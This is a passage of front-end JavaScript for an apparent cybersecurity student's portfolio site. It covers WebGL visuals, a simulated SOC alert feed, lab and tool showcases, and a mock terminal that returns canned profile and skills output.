          }
        }

        // Apply cell-noise flood reveal mask
        vec3 finalCol = mix(bgCol, outCol, floodGate);
        gl_FragColor = vec4(finalCol, 1.0);
      }
    `;

    function compile(type, src) {
      const sh = gl.createShader(type);
      gl.shaderSource(sh, src);
      gl.compileShader(sh);
      return sh;
    }

    const prog = gl.createProgram();
    gl.attachShader(prog, compile(gl.VERTEX_SHADER, vsSrc));
    gl.attachShader(prog, compile(gl.FRAGMENT_SHADER, fsSrc));
    gl.linkProgram(prog);
    gl.useProgram(prog);

    const buf = gl.createBuffer();
    gl.bindBuffer(gl.ARRAY_BUFFER, buf);
    gl.bufferData(gl.ARRAY_BUFFER, new Float32Array([-1, -1, 1, -1, -1, 1, 1, 1]), gl.STATIC_DRAW);
    const aPos = gl.getAttribLocation(prog, 'aPos');
    gl.enableVertexAttribArray(aPos);
    gl.vertexAttribPointer(aPos, 2, gl.FLOAT, false, 0, 0);

    const tex = gl.createTexture();
    gl.bindTexture(gl.TEXTURE_2D, tex);
    gl.texParameteri(gl.TEXTURE_2D, gl.TEXTURE_WRAP_S, gl.CLAMP_TO_EDGE);
    gl.texParameteri(gl.TEXTURE_2D, gl.TEXTURE_WRAP_T, gl.CLAMP_TO_EDGE);
    gl.texParameteri(gl.TEXTURE_2D, gl.TEXTURE_MIN_FILTER, gl.LINEAR);
    gl.texParameteri(gl.TEXTURE_2D, gl.TEXTURE_MAG_FILTER, gl.LINEAR);

    let texReady = false;
    const uploadImg = () => {
      gl.bindTexture(gl.TEXTURE_2D, tex);
      gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, gl.RGBA, gl.UNSIGNED_BYTE, portraitImg);
      texReady = true;
    };
    if (portraitImg.complete && portraitImg.naturalWidth > 0) {
      uploadImg();
    } else {
      portraitImg.addEventListener('load', uploadImg);
      portraitImg.addEventListener('error', () => portraitWrap.classList.add('is-fallback'));
    }

    const uTime = gl.getUniformLocation(prog, 'uTime');
    const uReveal = gl.getUniformLocation(prog, 'uReveal');
    const uMode = gl.getUniformLocation(prog, 'uMode');
    const uLightTheme = gl.getUniformLocation(prog, 'uLightTheme');
    const uMouse = gl.getUniformLocation(prog, 'uMouse');
    const uHover = gl.getUniformLocation(prog, 'uHover');

    let mx = 0;
    let my = 0;
    let hoverTarget = 0;
    let hoverSmooth = 0;
    let reveal = prefersReducedMotion ? 1 : 0;

    portraitWrap.addEventListener('pointermove', (e) => {
      const rect = portraitWrap.getBoundingClientRect();
      mx = ((e.clientX - rect.left) / rect.width) * 2 - 1;
      my = -(((e.clientY - rect.top) / rect.height) * 2 - 1);
      hoverTarget = 1;
      if (portraitCoords) {
        portraitCoords.textContent = `X:${mx.toFixed(2)} Y:${my.toFixed(2)}`;
      }
      if (portraitMode === 'volumetric' && !prefersReducedMotion) {
        portraitWrap.style.transform = `perspective(900px) rotateX(${(my * 6).toFixed(2)}deg) rotateY(${(mx * 6).toFixed(2)}deg)`;
      } else {
        portraitWrap.style.transform = '';
      }
    });

    portraitWrap.addEventListener('pointerleave', () => {
      hoverTarget = 0;
      portraitWrap.style.transform = '';
    });

    const startTime = performance.now();
    let revealStart = null;
    function renderPortrait(now) {
      requestAnimationFrame(renderPortrait);
      if (!texReady) return;

      const dpr = Math.min(window.devicePixelRatio || 1, 2);
      const w = Math.max(1, Math.floor(portraitCanvas.clientWidth * dpr));
      const h = Math.max(1, Math.floor(portraitCanvas.clientHeight * dpr));
      if (portraitCanvas.width !== w || portraitCanvas.height !== h) {
        portraitCanvas.width = w;
        portraitCanvas.height = h;
      }
      gl.viewport(0, 0, w, h);

      if (!document.body.classList.contains('is-preloading')) {
        if (revealStart === null) revealStart = now;
        reveal = prefersReducedMotion ? 1 : Math.min(1, (now - revealStart) / 700);
      }
      hoverSmooth += (hoverTarget - hoverSmooth) * 0.1;

      const modeMap = { volumetric: 0, dither: 1, points: 2, flat: 3 };
      const isLight = document.documentElement.getAttribute('data-theme') === 'light' ? 1 : 0;

      gl.uniform1f(uTime, (now - startTime) * 0.001);
      gl.uniform1f(uReveal, reveal);
      gl.uniform1f(uMode, modeMap[portraitMode] ?? 0);
      gl.uniform1f(uLightTheme, isLight);
      gl.uniform2f(uMouse, mx, my);
      gl.uniform1f(uHover, hoverSmooth);

      gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
    }
    requestAnimationFrame(renderPortrait);
  }
  initPortraitWebGL();

  // Portrait Mode Switcher
  document.querySelectorAll('[data-portrait-mode]').forEach((btn) => {
    btn.addEventListener('click', () => {
      soundEngine.playClick();
      portraitMode = btn.getAttribute('data-portrait-mode') || 'volumetric';
      document.querySelectorAll('[data-portrait-mode]').forEach((b) => b.classList.remove('is-active'));
      btn.classList.add('is-active');
      if (portraitMode !== 'volumetric' && portraitWrap) portraitWrap.style.transform = '';
    });
  });

  // =========================================================================
  // 5. Hold-to-Focus / Compress 3D Point Cloud
  // =========================================================================
  const heroSection = document.getElementById('hero');
  heroSection?.addEventListener('pointerdown', (e) => {
    if (!(e.target instanceof HTMLElement)) return;
    if (e.target.closest('a, button, input')) return;
    window.__epgHoldFocus = true;
  });
  window.addEventListener('pointerup', () => {
    window.__epgHoldFocus = false;
  });
  window.addEventListener('keydown', (e) => {
    const t = e.target;
    if (t instanceof HTMLElement && ['INPUT', 'TEXTAREA'].includes(t.tagName)) return;
    if (e.code === 'Space') {
      e.preventDefault();
      window.__epgHoldFocus = true;
    }
  });
  window.addEventListener('keyup', (e) => {
    if (e.code === 'Space') window.__epgHoldFocus = false;
  });

  // =========================================================================
  // 6. Reticle Cursor
  // =========================================================================
  const cursorLayer = document.getElementById('customCursorLayer');
  const cursorReticle = document.getElementById('cursorReticle');
  const cursorDiamond = document.getElementById('cursorDiamond');
  if (cursorLayer && cursorReticle && cursorDiamond && isFinePointer && !prefersReducedMotion) {
    const tgt = { x: window.innerWidth / 2, y: window.innerHeight / 2 };
    const pos = { x: tgt.x, y: tgt.y };
    let prevX = tgt.x;
    let tilt = 0;

    window.addEventListener('mousemove', (e) => {
      tgt.x = e.clientX;
      tgt.y = e.clientY;
      cursorLayer.classList.add('is-visible');
      cursorDiamond.style.transform = `translate3d(${tgt.x}px, ${tgt.y}px, 0)`;
    }, { passive: true });
    window.addEventListener('mousedown', () => cursorReticle.classList.add('is-pressed'));
    window.addEventListener('mouseup', () => cursorReticle.classList.remove('is-pressed'));
    document.addEventListener('mouseleave', () => cursorLayer.classList.remove('is-visible'));
    document.addEventListener('mouseover', (e) => {
      if (e.target instanceof HTMLElement && e.target.closest('.hoverable, a, button, input')) {
        cursorReticle.classList.add('is-hovered');
      }
    });
    document.addEventListener('mouseout', (e) => {
      if (e.target instanceof HTMLElement && e.target.closest('.hoverable, a, button, input')) {
        cursorReticle.classList.remove('is-hovered');
      }
    });

    const tick = () => {
      pos.x += (tgt.x - pos.x) * 0.19;
      pos.y += (tgt.y - pos.y) * 0.19;
      const vx = pos.x - prevX;
      prevX = pos.x;
      tilt += (Math.max(-8, Math.min(8, vx * 0.42)) - tilt) * 0.16;
      cursorReticle.style.transform = `translate3d(${pos.x}px, ${pos.y}px, 0) rotate(${tilt.toFixed(2)}deg)`;
      requestAnimationFrame(tick);
    };
    requestAnimationFrame(tick);
  }

  // =========================================================================
  // 7. Theme, Toast, Copy & Live Clocks
  // =========================================================================
  const yearEl = document.getElementById('currentYear');
  if (yearEl) yearEl.textContent = String(new Date().getFullYear());

  const toastEl = document.getElementById('toast');
  let toastTimer = null;
  function triggerToast(msg) {
    if (!toastEl) return;
    if (toastTimer) clearTimeout(toastTimer);
    toastEl.textContent = msg;
    toastEl.classList.add('show');
    toastTimer = window.setTimeout(() => toastEl.classList.remove('show'), 2500);
  }

  async function copyText(val, btn) {
    soundEngine.playClick();
    try {
      await navigator.clipboard.writeText(val);
      triggerToast(`Copied: ${val}`);
      if (btn) {
        const lbl = btn.querySelector('.scramble-wrap') || btn;
        const prev = lbl.textContent;
        lbl.textContent = 'COPIED ✓';
        window.setTimeout(() => {
          lbl.textContent = prev;
        }, 1600);
      }
    } catch {
      window.prompt('Copy:', val);
    }
  }

  const themeToggleBtn = document.getElementById('themeToggleBtn');
  const themeToggleLabel = document.getElementById('themeToggleLabel');
  function setTheme(next) {
    const resolved = next === 'light' ? 'light' : 'dark';
    document.documentElement.setAttribute('data-theme', resolved);
    if (themeToggleLabel) themeToggleLabel.textContent = resolved === 'light' ? 'DARK' : 'LIGHT';
    try {
      localStorage.setItem('epg_portfolio_theme', resolved);
    } catch {}
    return resolved;
  }
  try {
    const saved = localStorage.getItem('epg_portfolio_theme');
    if (saved === 'light' || saved === 'dark') setTheme(saved);
  } catch {}
  themeToggleBtn?.addEventListener('click', () => {
    soundEngine.playClick();
    const cur = document.documentElement.getAttribute('data-theme') || 'dark';
    const next = setTheme(cur === 'dark' ? 'light' : 'dark');
    triggerToast(`Theme: ${next.toUpperCase()}`);
  });

  const navClock = document.getElementById('navClock');
  const digitalClock = document.getElementById('digitalClock');
  const utcClockBadge = document.getElementById('utcClockBadge');
  function updateClocks() {
    const now = new Date();
    const ist = now.toLocaleTimeString('en-GB', { timeZone: 'Asia/Kolkata', hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false });
    const utc = now.toLocaleTimeString('en-GB', { timeZone: 'UTC', hour: '2-digit', minute: '2-digit', hour12: false });
    if (navClock) navClock.textContent = `CBE ${ist}`;
    if (digitalClock) digitalClock.textContent = ist;
    if (utcClockBadge) utcClockBadge.textContent = `UTC ${utc}`;
  }
  updateClocks();
  window.setInterval(updateClocks, 1000);

  // =========================================================================
  // 8. Act 02: Live Simulated SOC Triage Stream
  // =========================================================================
  const socFeedList = document.getElementById('socFeedList');
  const socVerdictText = document.getElementById('socVerdictText');
  const socStreamToggle = document.getElementById('socStreamToggle');
  const socStreamToggleLabel = document.getElementById('socStreamToggleLabel');
  let socStreamLive = true;
  let socOffset = 0;

  function renderSocFeed() {
    if (!socFeedList) return;
    socFeedList.innerHTML = '';
    for (let i = 0; i < 4; i++) {
      const ev = SOC_EVENTS[(socOffset + i) % SOC_EVENTS.length];
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'soc-event hoverable';
      btn.innerHTML = `<span class="soc-sev soc-sev--${ev.cls}"></span><span class="soc-msg"></span><span class="soc-time"></span>`;
      btn.children[0].textContent = `[${ev.sev}]`;
      btn.children[1].textContent = ev.msg;
      btn.children[2].textContent = ev.time;
      btn.addEventListener('click', () => {
        soundEngine.playClick();
        socFeedList.querySelectorAll('.soc-event').forEach((el) => el.classList.remove('is-selected'));
        btn.classList.add('is-selected');
        if (socVerdictText) socVerdictText.textContent = ev.verdict;
      });
      socFeedList.appendChild(btn);
    }
  }
  renderSocFeed();

  window.setInterval(() => {
    if (!socStreamLive) return;
    socOffset = (socOffset + 1) % SOC_EVENTS.length;
    renderSocFeed();
  }, 4200);

  socStreamToggle?.addEventListener('click', () => {
    soundEngine.playClick();
    socStreamLive = !socStreamLive;
    socStreamToggle.classList.toggle('is-live', socStreamLive);
    if (socStreamToggleLabel) socStreamToggleLabel.textContent = socStreamLive ? 'LIVE FEED' : 'PAUSED';
  });

  // =========================================================================
  // 9. Act 03: Five Security Domains + Attacker/Defender Lens
  // =========================================================================
  let activeDomainIdx = 0;
  let activePersp = 'defender';
  window.__epgActiveDomain = 0;

  const domainCode = document.getElementById('domainCode');
  const domainTitle = document.getElementById('domainTitle');
  const domainSummary = document.getElementById('domainSummary');
  const domainTraceLabel = document.getElementById('domainTraceLabel');
  const domainTraceCode = document.getElementById('domainTraceCode');
  const domainSignals = document.getElementById('domainSignals');
  const domainTools = document.getElementById('domainTools');

  function renderDomain(idx) {
    activeDomainIdx = idx;
    window.__epgActiveDomain = idx;
    const d = DOMAINS_DETAIL[idx];
    if (!d) return;

    document.querySelectorAll('#domainsList .domain-row').forEach((row) => {
      row.classList.toggle('is-active', Number(row.getAttribute('data-domain-idx')) === idx);
    });
    if (domainCode) domainCode.textContent = d.code;
    if (domainTitle) domainTitle.textContent = d.title;
    if (domainSummary) domainSummary.textContent = d.summary;

    const isDef = activePersp === 'defender';
    if (domainTraceLabel) domainTraceLabel.textContent = isDef ? d.defenderLabel : d.attackerLabel;
    if (domainTraceCode) domainTraceCode.textContent = isDef ? d.defenderTrace : d.attackerTrace;

    if (domainSignals) {
      domainSignals.innerHTML = '';
      d.signals.forEach((s) => {
        const li = document.createElement('li');
        li.textContent = s;
        domainSignals.appendChild(li);
      });
    }
    if (domainTools) {
      domainTools.innerHTML = '';
      d.tools.forEach((t) => {
        const span = document.createElement('span');
        span.className = 'tool-cell';
        span.textContent = t;
        domainTools.appendChild(span);
      });
    }
  }
  renderDomain(0);

  document.querySelectorAll('#domainsList .domain-row').forEach((row) => {
    const idx = Number(row.getAttribute('data-domain-idx'));
    row.addEventListener('click', () => {
      soundEngine.playClick();
      renderDomain(idx);
    });
    row.addEventListener('mouseenter', () => {
      soundEngine.playHover();
      renderDomain(idx);
    });
  });

  document.querySelectorAll('[data-persp]').forEach((btn) => {
    btn.addEventListener('click', () => {
      soundEngine.playClick();
      activePersp = btn.getAttribute('data-persp') || 'defender';
      document.querySelectorAll('[data-persp]').forEach((b) => b.classList.remove('is-active'));
      btn.classList.add('is-active');
      renderDomain(activeDomainIdx);
    });
  });

  // =========================================================================
  // 10. Act 04: Labs Ledger & Slide-Over Case Study Dossier
  // =========================================================================
  const labsGrid = document.getElementById('labsGrid');
  function renderLabs(filter = 'All') {
    if (!labsGrid) return;
    labsGrid.innerHTML = '';
    LAB_PROJECTS.forEach((lab) => {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = `lab-row hoverable ${filter !== 'All' && lab.category !== filter ? 'is-hidden' : ''}`;
      btn.setAttribute('data-lab-id', lab.id);
      btn.innerHTML = `
        <span class="lab-row__idx"></span>
        <div>
          <span class="lab-row__cat"></span>
          <h3 class="lab-row__title"></h3>
          <p class="lab-row__sum"></p>
        </div>
        <div class="lab-row__pipeline"></div>
        <span class="lab-row__cta">OPEN DOSSIER ↗</span>
      `;
      btn.querySelector('.lab-row__idx').textContent = lab.num;
      btn.querySelector('.lab-row__cat').textContent = `${lab.category.toUpperCase()} · ${lab.year}`;
      btn.querySelector('.lab-row__title').textContent = lab.title;
      btn.querySelector('.lab-row__sum').textContent = lab.summary;
      btn.querySelector('.lab-row__pipeline').textContent = lab.pipeline;
      btn.addEventListener('click', () => openLabDossier(lab.id));
      labsGrid.appendChild(btn);
    });
  }
  renderLabs('All');

  document.querySelectorAll('#labFilterRow .filter-tab').forEach((tab) => {
    tab.addEventListener('click', () => {
      soundEngine.playClick();
      document.querySelectorAll('#labFilterRow .filter-tab').forEach((t) => t.classList.remove('is-active'));
      tab.classList.add('is-active');
      renderLabs(tab.getAttribute('data-filter') || 'All');
    });
  });

  const dossierBackdrop = document.getElementById('detailModalBackdrop');
  const modalKicker = document.getElementById('modalKicker');
  const modalTitle = document.getElementById('modalTitle');
  const modalBody = document.getElementById('modalBody');
  const modalCloseBtn = document.getElementById('modalCloseBtn');

  function closeDossier() {
    dossierBackdrop?.setAttribute('hidden', '');
  }

  function openLabDossier(id) {
    const lab = LAB_PROJECTS.find((p) => p.id === id);
    if (!lab || !dossierBackdrop || !modalKicker || !modalTitle || !modalBody) return;
    soundEngine.playClick();
    modalKicker.textContent = `${lab.category.toUpperCase()} // ${lab.year}`;
    modalTitle.textContent = lab.title;
    modalBody.innerHTML = '';

    const p = document.createElement('p');
    p.textContent = lab.summary;
    modalBody.appendChild(p);

    const hPipe = document.createElement('h4');
    hPipe.textContent = 'ARCHITECTURE PIPELINE';
    modalBody.appendChild(hPipe);

    const pipeBox = document.createElement('div');
    pipeBox.className = 'modal-code-box';
    pipeBox.textContent = lab.pipeline;
    modalBody.appendChild(pipeBox);

    const hKey = document.createElement('h4');
    hKey.textContent = 'KEY TAKEAWAYS';
    modalBody.appendChild(hKey);

    const ul = document.createElement('ul');
    lab.highlights.forEach((item) => {
      const li = document.createElement('li');
      li.textContent = item;
      ul.appendChild(li);
    });
    modalBody.appendChild(ul);

    const hStack = document.createElement('h4');
    hStack.textContent = 'TOOLING & STACK';
    modalBody.appendChild(hStack);

    const row = document.createElement('div');
    row.className = 'domain-tools-row';
    lab.stack.forEach((tech) => {
      const s = document.createElement('span');
      s.className = 'tool-cell';
      s.textContent = tech;
      row.appendChild(s);
    });
    modalBody.appendChild(row);

    dossierBackdrop.removeAttribute('hidden');
  }

  function openDumpDossier(id) {
    const dump = CORE_DUMP_ENTRIES.find((d) => d.id === id);
    if (!dump || !dossierBackdrop || !modalKicker || !modalTitle || !modalBody) return;
    soundEngine.playClick();
    modalKicker.textContent = `${dump.code} · ${dump.readTime}`;
    modalTitle.textContent = dump.title;
    modalBody.innerHTML = '';

    dump.content.forEach((para) => {
      const p = document.createElement('p');
      p.textContent = para;
      modalBody.appendChild(p);
    });

    const hCmd = document.createElement('h4');
    hCmd.textContent = 'ANALYST COMMANDS';
    modalBody.appendChild(hCmd);

    const box = document.createElement('div');
    box.className = 'modal-code-box';
    dump.commands.forEach((cmd) => {
      const row = document.createElement('div');
      row.className = 'modal-cmd-row';
      const code = document.createElement('code');
      code.textContent = `$ ${cmd}`;
      const copyBtn = document.createElement('button');
      copyBtn.type = 'button';
      copyBtn.className = 'chrome-btn hoverable';
      copyBtn.textContent = 'COPY';
      copyBtn.addEventListener('click', () => copyText(cmd, copyBtn));
      row.appendChild(code);
      row.appendChild(copyBtn);
      box.appendChild(row);
    });
    modalBody.appendChild(box);

    dossierBackdrop.removeAttribute('hidden');
  }

  modalCloseBtn?.addEventListener('click', closeDossier);
  dossierBackdrop?.addEventListener('click', (e) => {
    if (e.target === dossierBackdrop) closeDossier();
  });

  // =========================================================================
  // 11. Act 05: Searchable 27-Tool Tactical Matrix & Core Dumps
  // =========================================================================
  const arsenalToolsGrid = document.getElementById('arsenalToolsGrid');
  const arsenalGroupLabel = document.getElementById('arsenalGroupLabel');
  const arsenalHoverCaption = document.getElementById('arsenalHoverCaption');
  const arsenalSearchInput = document.getElementById('arsenalSearchInput');
  let activeZone = 'All';

  function renderArsenal() {
    if (!arsenalToolsGrid || !arsenalGroupLabel || !arsenalHoverCaption) return;
    const query = (arsenalSearchInput?.value || '').trim().toLowerCase();
    arsenalToolsGrid.innerHTML = '';

    const items = [];
    SKILL_GROUPS.forEach((g) => {
      if (activeZone !== 'All' && g.category !== activeZone) return;
      g.items.forEach((it) => {
        if (!query || it.name.toLowerCase().includes(query) || it.role.toLowerCase().includes(query)) {
          items.push({ ...it, group: g.category });
        }
      });
    });

    arsenalGroupLabel.textContent = `${activeZone.toUpperCase()} // ${items.length} TOOLS`;
    if (items.length === 0) {
      arsenalHoverCaption.textContent = `No tools matched "${query}".`;
      return;
    }

    items.forEach((item) => {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'tool-tile hoverable';
      btn.innerHTML = `<span class="tool-tile__name"></span><span class="tool-tile__cat"></span>`;
      btn.children[0].textContent = item.name;
      btn.children[1].textContent = item.group;
      const inspect = () => {
        arsenalToolsGrid.querySelectorAll('.tool-tile').forEach((t) => t.classList.remove('is-active'));
        btn.classList.add('is-active');
        arsenalHoverCaption.textContent = `${item.name} — ${item.role}`;
      };
      btn.addEventListener('mouseenter', () => {
        soundEngine.playHover();
        inspect();
      });
      btn.addEventListener('click', () => {
        soundEngine.playClick();
        inspect();
      });
      arsenalToolsGrid.appendChild(btn);
    });
  }
  renderArsenal();

  document.querySelectorAll('#arsenalZoneTabs .filter-tab').forEach((tab) => {
    tab.addEventListener('click', () => {
      soundEngine.playClick();
      document.querySelectorAll('#arsenalZoneTabs .filter-tab').forEach((t) => t.classList.remove('is-active'));
      tab.classList.add('is-active');
      activeZone = tab.getAttribute('data-zone') || 'All';
      renderArsenal();
    });
  });
  arsenalSearchInput?.addEventListener('input', renderArsenal);

  const coreDumpList = document.getElementById('coreDumpList');
  if (coreDumpList) {
    CORE_DUMP_ENTRIES.forEach((dump) => {
      const row = document.createElement('article');
      row.className = 'dump-row hoverable';
      row.setAttribute('data-dump-id', dump.id);
      row.tabIndex = 0;
      row.innerHTML = `
        <div>
          <span class="dump-row__code"></span>
          <h3 class="dump-row__title"></h3>
          <p class="dump-row__excerpt"></p>
        </div>
        <span class="dump-row__meta"></span>
      `;
      row.querySelector('.dump-row__code').textContent = dump.code;
      row.querySelector('.dump-row__title').textContent = dump.title;
      row.querySelector('.dump-row__excerpt').textContent = dump.excerpt;
      row.querySelector('.dump-row__meta').textContent = `${dump.readTime} ↗`;
      row.addEventListener('click', () => openDumpDossier(dump.id));
      row.addEventListener('keydown', (e) => {
        if (e.key === 'Enter' || e.key === ' ') {
          e.preventDefault();
          openDumpDossier(dump.id);
        }
      });
      coreDumpList.appendChild(row);
    });
  }

  // =========================================================================
  // 12. Interactive Shell (Ops Terminal + Slide-Up Drawer)
  // =========================================================================
  const terminalOutput = document.getElementById('terminalOutput');
  const terminalInput = document.getElementById('terminalInput');
  const terminalSubmitBtn = document.getElementById('terminalSubmitBtn');

  const TABS_OUT = {
    profile: `<div class="term-line"><span class="term-prompt">ebenezer@kali:~$</span> <span class="term-cmd">whoami --verbose</span></div>
<div class="term-response text-gold">
  [IDENTITY] : ${PROFILE.name} (@${PROFILE.handle})<br />
  [COLLEGE]  : ${PROFILE.institution}<br />
  [FOCUS]    : SOC Triage · Network Forensics · VAPT · DFIR · AppSec<br />
  [OS_SETUP] : ${PROFILE.osPrimary} + ${PROFILE.osSecondary}<br />
  [LOCATION] : ${PROFILE.location} (${PROFILE.timezone})
</div>`,
    nmap: `<div class="term-line"><span class="term-prompt">ebenezer@kali:~$</span> <span class="term-cmd">nmap -sV ebenezer-paul.sec</span></div>
<div class="term-response">
  PORT &nbsp;&nbsp;&nbsp;&nbsp; STATE &nbsp; SERVICE &nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp; FOCUS_AREA<br />
  22/tcp &nbsp;&nbsp; open &nbsp;&nbsp; ssh-hardening &nbsp;&nbsp; Kali Hyprland &amp; Dual-Boot Ops<br />
  80/tcp &nbsp;&nbsp; open &nbsp;&nbsp; appsec-http &nbsp;&nbsp;&nbsp;&nbsp; OWASP Top-10 / Burp Suite / FFUF<br />
  443/tcp &nbsp; open &nbsp;&nbsp; net-sec-tls &nbsp;&nbsp;&nbsp;&nbsp; Wireshark / tshark / Wi-Fi Audit<br />
  514/udp &nbsp; open &nbsp;&nbsp; soc-syslog &nbsp;&nbsp;&nbsp;&nbsp;&nbsp; Splunk / Wazuh / Sysmon Triage<br />
  8080/tcp open &nbsp;&nbsp; dfir-forensics &nbsp; Autopsy / Volatility / Memory Lab
</div>`,
    telemetry: `<div class="term-line"><span class="term-prompt">ebenezer@kali:~$</span> <span class="term-cmd">uname -a</span></div>
<div class="term-response text-ok">
  Linux kali-hyprland 6.11.2-kali-amd64 #1 SMP PREEMPT_DYNAMIC x86_64 GNU/Linux (Dual-Boot: Windows 11)
</div>`,
    contact: `<div class="term-line"><span class="term-prompt">ebenezer@kali:~$</span> <span class="term-cmd">netstat --direct-reach</span></div>
<div class="term-response">
  &gt; Email &nbsp;&nbsp;&nbsp;: ${PROFILE.email}<br />
  &gt; Phone &nbsp;&nbsp;&nbsp;: ${PROFILE.phone}<br />
  &gt; GitHub &nbsp;&nbsp;: ${PROFILE.github}<br />
  &gt; LinkedIn : ${PROFILE.linkedin}
</div>`,
  };

  document.querySelectorAll('.tab-cmd').forEach((tab) => {
    tab.addEventListener('click', () => {
      soundEngine.playClick();
      document.querySelectorAll('.tab-cmd').forEach((t) => t.classList.remove('is-active'));
      tab.classList.add('is-active');
      const key = tab.getAttribute('data-tab');
      if (key && TABS_OUT[key] && terminalOutput) {
        terminalOutput.innerHTML = TABS_OUT[key];
      }
    });
  });

  function getShellOutput(cmd) {
    const low = cmd.trim().toLowerCase();
    if (low === 'help') {
      return [
        { kind: 'accent', text: 'Commands: whoami | nmap | cat skills.txt | cat projects.json | uname -a | theme light/dark | clear | exit' },
      ];
    }
    if (low === 'whoami') {
      return [
        { kind: 'accent', text: `${PROFILE.name} (@${PROFILE.handle}) — ${PROFILE.headline}` },
        { kind: 'out', text: `${PROFILE.institution} | ${PROFILE.osPrimary} + ${PROFILE.osSecondary}` },
        { kind: 'out', text: `Email: ${PROFILE.email} | Phone: ${PROFILE.phone}` },
      ];
    }
    if (low.startsWith('nmap')) {
      return [
        { kind: 'accent', text: 'Nmap scan report for ebenezer-paul.sec (127.0.0.1)' },
        { kind: 'out', text: '22/tcp open ssh-hardening | 80/tcp open appsec-http | 443/tcp open net-sec-tls | 514/udp open soc-syslog | 8080/tcp open dfir-forensics' },
      ];
    }
    if (low === 'cat skills.txt' || low === 'skills') {
      const out = [{ kind: 'accent', text: '# === EBENEZER PAUL G // CYBERSECURITY ARSENAL ===' }];
      SKILL_GROUPS.forEach((g) => {
        out.push({ kind: 'accent', text: `[${g.category}]` });
        out.push({ kind: 'out', text: '  ' + g.items.map((i) => i.name).join(' · ') });
      });
      return out;
    }
    if (low === 'cat projects.json' || low === 'labs') {
      return JSON.stringify(
        LAB_PROJECTS.map((p) => ({ id: p.id, title: p.title, category: p.category, stack: p.stack })),
        null,
        2
      ).split('\n').map((l) => ({ kind: 'out', text: l }));
    }
    if (low === 'uname -a') {
      return [{ kind: 'out', text: 'Linux kali-hyprland 6.11.2-kali-amd64 #1 SMP PREEMPT_DYNAMIC x86_64 GNU/Linux (Dual-Boot: Windows 11)' }];
    }
    if (low === 'theme light' || low === 'theme dark') {
      const t = setTheme(low.endsWith('light') ? 'light' : 'dark');
      return [{ kind: 'accent', text: `Theme set to ${t}.` }];
    }
    return [{ kind: 'error', text: `zsh: command not found: ${cmd}. Try 'help'.` }];
  }

  function runInlineCmd(raw) {
    const cmd = raw.trim();
    if (!cmd || !terminalOutput) return;
    if (cmd.toLowerCase() === 'clear') {
      terminalOutput.innerHTML = '';
      return;
    }
    const line = document.createElement('div');
    line.className = 'term-line';
    line.innerHTML = `<span class="term-prompt">ebenezer@kali:~$</span> <span class="term-cmd"></span>`;
    line.querySelector('.term-cmd').textContent = cmd;
    terminalOutput.appendChild(line);

    const resp = document.createElement('div');
    resp.className = 'term-response';
    getShellOutput(cmd).forEach((e) => {
      const d = document.createElement('div');
      if (e.kind === 'accent') d.className = 'text-gold';
      if (e.kind === 'error') d.style.color = '#f87171';
      d.textContent = e.text;
      resp.appendChild(d);
    });
    terminalOutput.appendChild(resp);
    terminalOutput.scrollTop = terminalOutput.scrollHeight;
  }

  terminalInput?.addEventListener('keydown', (e) => {
    soundEngine.playKeystroke();
    if (e.key === 'Enter') {
      runInlineCmd(terminalInput.value);
      terminalInput.value = '';
    }
  });
  terminalSubmitBtn?.addEventListener('click', () => {
    if (terminalInput) {
      runInlineCmd(terminalInput.value);
      terminalInput.value = '';
    }
  });

  // Slide-Up Terminal Drawer
  const terminalDrawer = document.getElementById('terminalDrawer');
  const drawerToggleBtn = document.getElementById('drawerToggleBtn');
  const drawerCloseBtn = document.getElementById('drawerCloseBtn');
  const openDrawerHeroBtn = document.getElementById('openDrawerHeroBtn');
  const drawerTerminalBody = document.getElementById('drawerTerminalBody');
  const drawerTerminalInput = document.getElementById('drawerTerminalInput');
  const hist = [];
  let hIdx = -1;

  function setDrawerOpen(open) {
    if (!terminalDrawer || !drawerToggleBtn) return;
    soundEngine.playClick();
    if (open) {
      terminalDrawer.removeAttribute('hidden');
      drawerToggleBtn.classList.add('is-active');
      window.setTimeout(() => drawerTerminalInput?.focus(), 50);
    } else {
      terminalDrawer.setAttribute('hidden', '');
      drawerToggleBtn.classList.remove('is-active');
    }
  }

  function runDrawerCmd(raw) {
    const cmd = raw.trim();
    if (!cmd || !drawerTerminalBody) return;
    hist.unshift(cmd);
    hIdx = -1;
    if (cmd.toLowerCase() === 'clear') {
      drawerTerminalBody.innerHTML = '';
      return;
    }
    if (cmd.toLowerCase() === 'exit') {
      setDrawerOpen(false);
      return;
    }
    const p = document.createElement('pre');
    p.className = 'term-line is-cmd';
    p.textContent = `ebenezer@kali:~$ ${cmd}`;
    drawerTerminalBody.appendChild(p);
    getShellOutput(cmd).forEach((e) => {
      const o = document.createElement('pre');
      o.className = `term-line is-${e.kind}`;
      o.textContent = e.text;
      drawerTerminalBody.appendChild(o);
    });
    drawerTerminalBody.scrollTop = drawerTerminalBody.scrollHeight;
  }

  drawerToggleBtn?.addEventListener('click', () => setDrawerOpen(Boolean(terminalDrawer?.hasAttribute('hidden'))));
  drawerCloseBtn?.addEventListener('click', () => setDrawerOpen(false));
  openDrawerHeroBtn?.addEventListener('click', () => setDrawerOpen(true));
  document.querySelectorAll('[data-drawer-cmd]').forEach((c) => {
    c.addEventListener('click', () => {
      const cmd = c.getAttribute('data-drawer-cmd');
      if (cmd) runDrawerCmd(cmd);
    });
  });

  drawerTerminalInput?.addEventListener('keydown', (e) => {
    soundEngine.playKeystroke();
    if (e.key === 'Enter') {
      runDrawerCmd(drawerTerminalInput.value);
      drawerTerminalInput.value = '';
    } else if (e.key === 'ArrowUp' && hist.length) {
      e.preventDefault();
      hIdx = Math.min(hIdx + 1, hist.length - 1);
      drawerTerminalInput.value = hist[hIdx];
    } else if (e.key === 'ArrowDown') {
      e.preventDefault();
      if (hIdx > 0) {
        hIdx--;
        drawerTerminalInput.value = hist[hIdx];
      } else {
        hIdx = -1;
        drawerTerminalInput.value = '';
      }
    }
  });

  // =========================================================================
  // 13. Navigation, Audio Controls, Copy & Command Palette
  // =========================================================================
  const chapterIds = ['hero', 'ops', 'domains', 'labs', 'arsenal', 'contact'];
  function jumpToChapter(id) {
    soundEngine.playClick();
